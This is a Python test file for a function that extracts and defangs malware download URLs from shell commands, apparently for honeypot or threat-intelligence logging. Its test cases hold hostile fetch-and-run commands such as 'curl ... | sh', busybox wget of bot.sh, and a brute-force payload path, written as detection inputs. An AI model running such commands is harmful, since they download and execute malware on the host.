import pytest

from scripts.payload_delivery import command_delivery_urls


@pytest.mark.parametrize(("command", "path"), [
    ("busybox wget http://198.51.100.10/bot.sh", "bot.sh"),
    ("sh -c 'curl -fsSL http://198.51.100.10/a.sh | sh'", "a.sh"),
    ("(wget http://198.51.100.10/b.sh)", "b.sh"),
    ("if true; then curl http://198.51.100.10/c.sh; fi", "c.sh"),
    ('nohup timeout 10 /usr/bin/wget http://198.51.100.10/d.sh', "d.sh"),
    ('while true; do busybox wget http://198.51.100.10/e.sh; done', "e.sh"),
])
def test_fetch_wrappers(command, path):
    assert list(command_delivery_urls(command)) == [
        ("198.51.100[.]10", f"hxxp://198.51.100[.]10/{path}")
    ]
    assert list(command_delivery_urls(command, public_only=True)) == []


@pytest.mark.parametrize("command", [
    "echo http://198.51.100.10/ignored",
    "echo 'curl http://198.51.100.10/ignored'",
    "curl -s ipinfo.io/org && echo http://198.51.100.10/ignored",
    "curl -s ipinfo.io/org || echo http://198.51.100.10/ignored",
])
def test_ignores_urls_in_other_commands(command):
    assert list(command_delivery_urls(command)) == []


def test_fetch_url_stops_before_shell_expansion():
    assert list(command_delivery_urls("wget http://5.189.149.171/f/brute/m/.16_$(uname -m)")) == [
        ("5.189.149[.]171", "hxxp://5.189.149[.]171/f/brute/m/.16_")
    ]
